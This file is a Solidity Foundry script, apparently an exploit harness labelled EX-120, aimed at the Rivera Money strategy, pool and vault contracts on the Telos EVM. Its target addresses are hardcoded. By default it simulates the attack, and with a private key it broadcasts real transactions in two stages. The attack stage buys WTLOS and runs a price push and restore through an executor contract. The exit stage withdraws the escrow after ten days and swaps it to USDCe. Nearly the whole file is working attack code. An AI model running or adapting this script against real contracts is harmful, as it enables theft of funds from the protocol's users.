// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "../src/RiveraExecutor.sol";

interface Vm120 {
    function envString(string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata, address defaultValue) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
}

/// EX-120 Rivera Money broadcast script (Telos EVM chain id 40).
/// DRY_RUN=1 (default): deploys executor locally, wraps 70k TLOS test balance, runs full
/// attack + 10-day warp + exit against the connected RPC state; sends no transaction.
/// DRY_RUN=0 + STAGE=attack: broadcast deploy + USDCe->WTLOS buy + attack.
/// DRY_RUN=0 + STAGE=exit: after 10 days, broadcast exit(executor) to withdraw escrow, wrap, sell WTLOS->USDCe.
contract DryRunHarness {
    Vm120 constant vm = Vm120(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint160 constant PUSH_60000 = uint160(3945129629379410362911094631);
    uint160 constant RESTORE_2225 = uint160(88550787793668023840983285416);
    event DryRunResult(uint256 usdcOut, uint256 wtlosBought, uint256 escrowTlos);
    function run(uint256 x, uint256 dep) external returns (uint256 usdcOut) {
        RiveraExecutor exec = new RiveraExecutor();
        vm.deal(address(this), 70000e18);
        exec.wrapNative{value: 70000e18}();
        uint256 w0 = IERC20E(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E).balanceOf(address(exec));
        exec.attack(x, dep, PUSH_60000, RESTORE_2225);
        uint256 esc = ITelosEscrowE(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855).balanceOf(address(exec));
        vm.warp(block.timestamp + 864000 + 1);
        usdcOut = exec.exit(0);
        emit DryRunResult(usdcOut, w0, esc);
    }
}

contract EX120Rivera {
    Vm120 constant vm = Vm120(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant WTLOS = 0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E;
    address constant USDCe = 0xF1815bd50389c46847f0Bda824eC8da914045D14;
    address constant STRATEGY = 0x6c6775C38974eB57d06E710020fFF78512BcBfB6;
    address constant POOL = 0xF9a8400FA03316aF5f49654D43676f8A29B164DC;
    address constant VAULT = 0x67e07BFfce318ADbA7b08618CBf4B8E271499197;
    uint160 constant PUSH_60000 = uint160(3945129629379410362911094631);
    uint160 constant RESTORE_2225 = uint160(88550787793668023840983285416);

    event Params(uint256 usdcIn, uint256 xToStlos, uint256 depositWtlos);

    function run() external {
        uint256 dry = vm.envOr("DRY_RUN", uint256(1));
        if (dry != 0) {
            _dryRun();
        } else {
            _broadcast();
        }
    }

    function _preflight() internal view {
        require(STRATEGY.code.length > 0 && POOL.code.length > 0 && VAULT.code.length > 0, "chain mismatch/no code");
        (bool ok, bytes memory data) = STRATEGY.staticcall(abi.encodeWithSignature("paused()"));
        require(ok && data.length >= 32 && abi.decode(data, (bool)) == false, "strategy paused");
        (ok, data) = POOL.staticcall(abi.encodeWithSignature("token0()"));
        require(ok && abi.decode(data, (address)) == 0xB4B01216a5Bc8F1C8A33CD990A1239030E60C905, "pool token0 mismatch");
        (ok, data) = VAULT.staticcall(abi.encodeWithSignature("asset()"));
        require(ok && abi.decode(data, (address)) == WTLOS, "vault asset mismatch");
    }

    function _dryRun() internal {
        _preflight();
        uint256 x = vm.envOr("X_TO_STLOS", uint256(45000e18));
        uint256 dep = vm.envOr("DEPOSIT_WTLOS", uint256(10000e18));
        require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not supply PRIVATE_KEY");
        DryRunHarness h = new DryRunHarness();
        uint256 usdcOut = h.run(x, dep);
        require(usdcOut > 0, "exit returned 0");
        emit Params(425000000, x, dep);
    }

    function _broadcast() internal {
        _preflight();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(pk != 0, "PRIVATE_KEY required");
        string memory stage = vm.envString("STAGE");
        if (keccak256(bytes(stage)) == keccak256(bytes("attack"))) {
            uint256 usdcIn = vm.envOr("USDC_IN", uint256(425000000));
            uint256 minWtl = vm.envOr("MIN_WTLOS_OUT", uint256(60000e18));
            uint256 x = vm.envOr("X_TO_STLOS", uint256(45000e18));
            uint256 dep = vm.envOr("DEPOSIT_WTLOS", uint256(10000e18));
            vm.startBroadcast(pk);
            RiveraExecutor exec = new RiveraExecutor();
            IERC20E(USDCe).approve(address(exec), usdcIn);
            exec.buyWTLOS(usdcIn, minWtl);
            exec.attack(x, dep, PUSH_60000, RESTORE_2225);
            vm.stopBroadcast();
        } else if (keccak256(bytes(stage)) == keccak256(bytes("exit"))) {
            address execAddr = vm.envOr("EXECUTOR_ADDRESS", address(0));
            require(execAddr != address(0), "EXECUTOR_ADDRESS required");
            uint256 minUsdc = vm.envOr("MIN_USDC_OUT", uint256(400000000));
            vm.startBroadcast(pk);
            RiveraExecutor(payable(execAddr)).exit(minUsdc);
            vm.stopBroadcast();
        } else {
            revert("unknown STAGE");
        }
    }
}
